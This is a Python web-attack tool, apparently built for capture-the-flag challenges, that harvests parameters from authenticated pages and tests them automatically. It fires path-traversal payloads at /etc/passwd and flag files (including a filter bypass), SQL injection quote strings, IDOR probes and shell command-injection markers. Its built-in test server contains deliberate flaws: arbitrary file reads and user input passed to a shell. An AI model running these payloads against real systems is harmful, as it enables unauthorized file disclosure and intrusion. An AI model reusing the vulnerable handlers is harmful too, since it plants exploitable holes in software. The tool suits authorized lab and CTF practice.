#!/usr/bin/env python3
"""paramtriage —— 认证态页面的参数面分诊器(实战教训工具化)。

定位:登录成功后的第一动作不是挖隐藏端点,而是**分诊看得见的参数**。
实战翻车:被页面注释里的"临时开放接口"带去 fuzz /api/* 全 404,而首页
明摆的 `download.php?id=xxx.pdf`(文件名型参数=穿越高发)没先打,白费
一轮;另一题的 WAF 双写 `....//` 也是手搓 4 发才发现。本工具把
「提取参数 → 语义分类 → 逐类小电池」一条命令化。

流程:
  1. 拉页面(--url,带 --cookie),提取全部参数面:
     <a href="?k=v"> 查询串 + <form> 的全部 input(POST 表单按 POST 打)
  2. 语义分诊:
     - travel(文件/路径型):name 命中 file|path|doc|page|include|template|
       lang|view|read|name|dir|src 且值带扩展名,或 name 强命中 file|path
       → 穿越电池
     - sqli(数值 id 型):id/uid/*_id/no + 值纯数字 → 引号差分 + IDOR(±1)
     - cmd(格式/命令型):format|cmd|exec|convert|ext|type → 标记回显探测
     - ssrf(url 型):url|redirect|next|callback|goto → 只提示不探测
  3. 穿越电池(含旗位,一发全试):
     ../../../../etc/passwd | /etc/passwd | ..%2f..%2f..%2f..%2fetc%2fpasswd |
     ....//....//....//....//etc/passwd | /flag.txt | /challenge/flag.txt |
     ../../../flag.txt | ../../../challenge/flag.txt | ....//challenge/flag.txt
     判定:root: 族 / flag{...} / 与基线显著 diff。
  4. 引号差分:值后加 ' → 500/SQL 报错/diff 即标可疑。

用法:
  python3 paramtriage.py --url http://h/dashboard.php [--cookie 'PHPSESSID=x']
      [--timeout 8] [--selftest]
"""
import argparse
import difflib
import re
import sys
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urljoin, urlsplit, parse_qsl, quote

try:
    import requests
except ImportError:
    print("paramtriage.py needs `requests`", file=sys.stderr)
    sys.exit(2)

FLAG_RE = re.compile(r"flag\{[^}\s]{4,}\}|FLAG\{[^}\s]{4,}\}", re.I)
PASSWD_RE = re.compile(r"root:[x*!]:0:0:|daemon:.*nologin", re.I)
SQL_ERR_RE = re.compile(
    r"SQL syntax|sqlite3\.|mysql|psycopg|ORMError|Traceback \(most recent", re.I)

FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.S | re.I)
INPUT_RE = re.compile(r"<input\b([^>]*)>", re.I)
A_RE = re.compile(r"<a\b[^>]*href=[\"']([^\"']+)[\"']", re.I)
ATTR_RE = re.compile(
    r"([a-zA-Z-]+)\s*=\s*\"([^\"]*)\"|([a-zA-Z-]+)\s*=\s*'([^']*)'")

FILE_STRONG = re.compile(r"file|path|dir|include|template", re.I)
FILE_WEAK = re.compile(r"doc|page|lang|view|read|name|src|attach", re.I)
ID_RE = re.compile(r"^(id|uid|pid|no|num)$|_id$", re.I)
CMD_RE = re.compile(r"format|cmd|exec|convert|ext|type|target", re.I)
URL_RE = re.compile(r"url|redirect|next|return|callback|goto|link", re.I)
EXT_RE = re.compile(r"^\S+\.\w{1,5}$")

TRAV_PAYLOADS = [
    ("dotdot-passwd", "../../../../etc/passwd"),
    ("abs-passwd", "/etc/passwd"),
    ("enc-passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd"),
    ("dbl-passwd", "....//....//....//....//etc/passwd"),
    ("abs-flag", "/flag.txt"),
    ("abs-chal", "/challenge/flag.txt"),
    ("dotdot-flag", "../../../flag.txt"),
    ("dotdot-chal", "../../../challenge/flag.txt"),
    ("dbl-chal", "....//challenge/flag.txt"),
]
QUOTE_PAYLOADS = [("'", "quote"), ("\" and \"\"=", "dblquote"),
                  ("' or '1'='1", "or11")]


def _attrs(tag):
    d = {}
    for m in ATTR_RE.finditer(tag):
        k = (m.group(1) or m.group(3) or "").lower()
        v = m.group(2) if m.group(2) is not None else m.group(4)
        if k:
            d[k] = v or ""
    return d


def harvest(page_url, body, sess, timeout):
    """返回 [(full_url, method, param, value, where)]"""
    found, seen = [], set()

    def add(url, method, param, value, where):
        key = (urlsplit(url).path, method, param)
        if param and key not in seen:
            seen.add(key)
            found.append((url, method, param, value, where))

    for href in A_RE.findall(body):
        u = urljoin(page_url, href)
        if u.startswith("http") and urlsplit(u).netloc:
            for k, v in parse_qsl(urlsplit(u).query):
                add(u, "GET", k, v, "link")
    for m in FORM_RE.finditer(body):
        fat, fbody = _attrs(m.group(1)), m.group(2)
        action = urljoin(page_url, fat.get("action") or "")
        method = (fat.get("method") or "GET").upper()
        for t in INPUT_RE.finditer(fbody):
            i = _attrs(t.group(1))
            if i.get("name") and str(i.get("type", "text")).lower() not in (
                    "submit", "button", "reset", "file", "image"):
                add(action, method if method == "POST" else "GET",
                    i["name"], i.get("value", ""), "form")
    return found


def classify(param, value):
    if FILE_STRONG.search(param) or (FILE_WEAK.search(param) and EXT_RE.match(value or "")):
        return "travel"
    if ID_RE.search(param) and (value or "").isdigit():
        return "sqli"
    if CMD_RE.search(param):
        return "cmd"
    if URL_RE.search(param):
        return "ssrf"
    if EXT_RE.match(value or ""):
        return "travel"
    return "?"


def send_raw(sess, url, method, param, payload, timeout, others):
    """精确控制编码(%、/、: 保留原样)地发一个参数。"""
    pairs = [(k, v) for k, v in others.items() if k != param]
    pairs.append((param, payload))
    qs = "&".join(f"{k}={quote(str(v), safe='/:%')}" for k, v in pairs)
    try:
        if method == "POST":
            r = sess.post(url, data=qs, timeout=timeout,
                          headers={"Content-Type": "application/x-www-form-urlencoded"},
                          allow_redirects=False)
        else:
            base = url.split("?", 1)[0]
            r = sess.get(base + "?" + qs, timeout=timeout, allow_redirects=False)
        return r.status_code, r.text
    except Exception as e:
        return 0, f"ERR:{type(e).__name__}"


def run(args) -> int:
    sess = requests.Session()
    for c in args.cookie or []:
        k, _, v = c.partition("=")
        sess.cookies.set(k, v)
    try:
        r = sess.get(args.url, timeout=args.timeout)
    except Exception as e:
        print(f"[!] 页面拉取失败: {e}", file=sys.stderr)
        return 2
    body = r.text
    params = harvest(args.url, body, sess, args.timeout)
    if not params:
        print("[*] 页面上没提取到任何参数(链接查询串/表单)。")
        return 0

    print(f"== 参数面分诊(共 {len(params)} 个参数)")
    rows = []
    for url, method, param, value, where in params:
        cls = classify(param, value)
        rows.append((url, method, param, value, where, cls))
        print(f"  [{cls:6}] {method:4} {param}={value[:24]!r}  ({where}) "
              f"-> {urlsplit(url).path}")
    hits = []
    print("\n== 电池执行")
    for url, method, param, value, where, cls in rows:
        oth = {p: v for u2, m2, p, v, _ in params if (u2, m2, p) != (url, method, param)}
        # 基线
        b_st, b_body = send_raw(sess, url, method, param, value or "x", args.timeout, oth)
        if cls == "travel":
            weak = False
            for tag, pl in TRAV_PAYLOADS:
                st, body2 = send_raw(sess, url, method, param, pl, args.timeout, oth)
                norm = re.sub(r"\s+", " ", body2)
                bnorm = re.sub(r"\s+", " ", b_body)
                ratio = difflib.SequenceMatcher(None, bnorm, norm).ratio()
                fm, pm = FLAG_RE.search(body2), PASSWD_RE.search(body2)
                if fm or pm:
                    detail = fm.group(0) if fm else "passwd 内容"
                    print(f"  [+] travel {urlsplit(url).path}?{param} "
                          f"[{tag}] => {detail}  <<< 命中")
                    hits.append(("travel", url, method, param, pl, detail))
                    break
                if not weak and ((st != b_st and st not in (0,)) or ratio < 0.85):
                    weak = True
                    print(f"  [?] travel {urlsplit(url).path}?{param} "
                          f"[{tag}] => {st} diff={ratio:.2f}(响应变化但无 "
                          f"passwd/flag 证据——可能是拦截页/报错页,人工核对)")
        elif cls == "sqli":
            for pl, tag in QUOTE_PAYLOADS:
                st, body2 = send_raw(sess, url, method, param, (value or "1") + pl,
                                     args.timeout, oth)
                norm = re.sub(r"\s+", " ", body2)
                bnorm = re.sub(r"\s+", " ", b_body)
                ratio = difflib.SequenceMatcher(None, bnorm, norm).ratio()
                if SQL_ERR_RE.search(body2) or st != b_st and st != 0 or ratio < 0.85:
                    print(f"  [?] sqli  {urlsplit(url).path}?{param} [{tag}] => "
                          f"{st} diff={ratio:.2f}"
                          + (" SQL报错" if SQL_ERR_RE.search(body2) else "") + "  <<< 可疑")
                    hits.append(("sqli", url, method, param, pl, f"{st}"))
                    break
            # IDOR:±1
            if (value or "").isdigit():
                st, body2 = send_raw(sess, url, method, param, str(int(value) + 1),
                                     args.timeout, oth)
                norm = re.sub(r"\s+", " ", body2)
                bnorm = re.sub(r"\s+", " ", b_body)
                if difflib.SequenceMatcher(None, bnorm, norm).ratio() < 0.85:
                    print(f"  [?] idor  {urlsplit(url).path}?{param} "
                          f"[id+1] => 内容变化(IDOR 候选)")
                    hits.append(("idor", url, method, param, str(int(value) + 1), "diff"))
        elif cls == "cmd":
            mark = "PTRIAGEMARK"
            for conn in ("; ", "|", " && "):
                st, body2 = send_raw(sess, url, method, param,
                                     (value or "x") + conn + "echo " + mark,
                                     args.timeout, oth)
                if mark in body2:
                    print(f"  [+] cmd   {urlsplit(url).path}?{param} "
                          f"[{conn.strip()}] => 标记回显  <<< 命中")
                    hits.append(("cmd", url, method, param, conn, "echo marker"))
                    break
        elif cls == "ssrf":
            print(f"  [i] ssrf  {urlsplit(url).path}?{param} → 候选 SSRF/开放重定向,"
                  f"用 --url 外带验证(本工具不自动打)")

    print("\n== 结论")
    if hits:
        for cls, url, method, param, pl, detail in hits:
            print(f"  [{cls}] {urlsplit(url).path} 参数 {param} "
                  f"payload={pl!r} ({detail})")
        return 0
    print("  参数面无命中;转隐藏端点枚举(dirsearch/fuzz.py)。")
    return 1


# ---------------- selftest ----------------
class _Mock(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _send(self, b, status=200, ctype="text/html"):
        if isinstance(b, str):
            b = b.encode()
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        if self.path == "/dash.php":
            return self._send(
                '<a href="/download.php?id=doc.pdf">d</a>'
                '<a href="/item.php?uid=1">i</a>'
                '<a href="/view.php?file=notes.txt">v</a>')
        q = dict(parse_qsl(urlsplit(self.path).query))
        if self.path.startswith("/download.php"):
            fid = q.get("id", "")
            safe = fid.replace("../", "")
            if ".." in safe or safe.startswith("/"):
                try:
                    with open("." + safe if not safe.startswith("/") else safe) as f:
                        return self._send(f.read())
                except Exception:
                    pass
            return self._send("错误:文件不存在")
        if self.path.startswith("/view.php"):
            f = q.get("file", "")
            if ".." in f:
                return self._send("hacked attempt blocked")
            return self._send("notes content")
        if self.path.startswith("/item.php"):
            uid = q.get("uid", "")
            if "'" in uid:
                return self._send(
                    "<html>Traceback (most recent call last): SQL syntax error</html>",
                    status=500)
            return self._send(f"<html>item {uid}</html>")
        self._send("404", status=404)

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        q = dict(parse_qsl(self.rfile.read(n).decode()))
        if self.path == "/conv.php":
            fmt = q.get("format", "")
            if ";" in fmt or "|" in fmt:
                import subprocess
                out = subprocess.run("echo base; " + fmt, shell=True,
                                     capture_output=True, text=True).stdout
                return self._send(out)
            return self._send("converted:" + fmt)
        self._send("404", status=404)


def selftest() -> int:
    import os
    os.chdir("/tmp")
    with open("/tmp/notes.txt", "w") as f:
        f.write("selftest file\n")
    with open("/tmp/selfflag.txt", "w") as f:
        f.write("flag{paramtriage-selftest}\n")
    srv = HTTPServer(("127.0.0.1", 0), _Mock)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    ap = argparse.Namespace(url=f"http://127.0.0.1:{port}/dash.php",
                            cookie=[], timeout=5)
    import io, contextlib
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        rc = run(ap)
    out = buf.getvalue()
    checks = [
        ("travel 命中 download.php", "[+] travel /download.php" in out),
        ("未误报 view.php", "[+] travel /view.php" not in out),
        ("sqli 可疑 item.php", "sqli  /item.php" in out),
    ]
    ok = all(c for _, c in checks)
    for name, c in checks:
        print(f"  [{'PASS' if c else 'FAIL'}] {name}")
    if not ok:
        print("---- 输出 ----\n" + out)
    srv.shutdown()
    print("[selftest]", "全部 PASS" if ok else "存在 FAIL——禁止带病上场")
    return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser(prog="paramtriage",
                                 description="认证态页面参数面分诊器")
    ap.add_argument("--url", required=not "--selftest" in sys.argv)
    ap.add_argument("--cookie", action="append", help="Cookie k=v,可重复")
    ap.add_argument("--timeout", type=float, default=8)
    ap.add_argument("--selftest", action="store_true")
    args = ap.parse_args()
    if args.selftest:
        return selftest()
    return run(args)


if __name__ == "__main__":
    sys.exit(main())
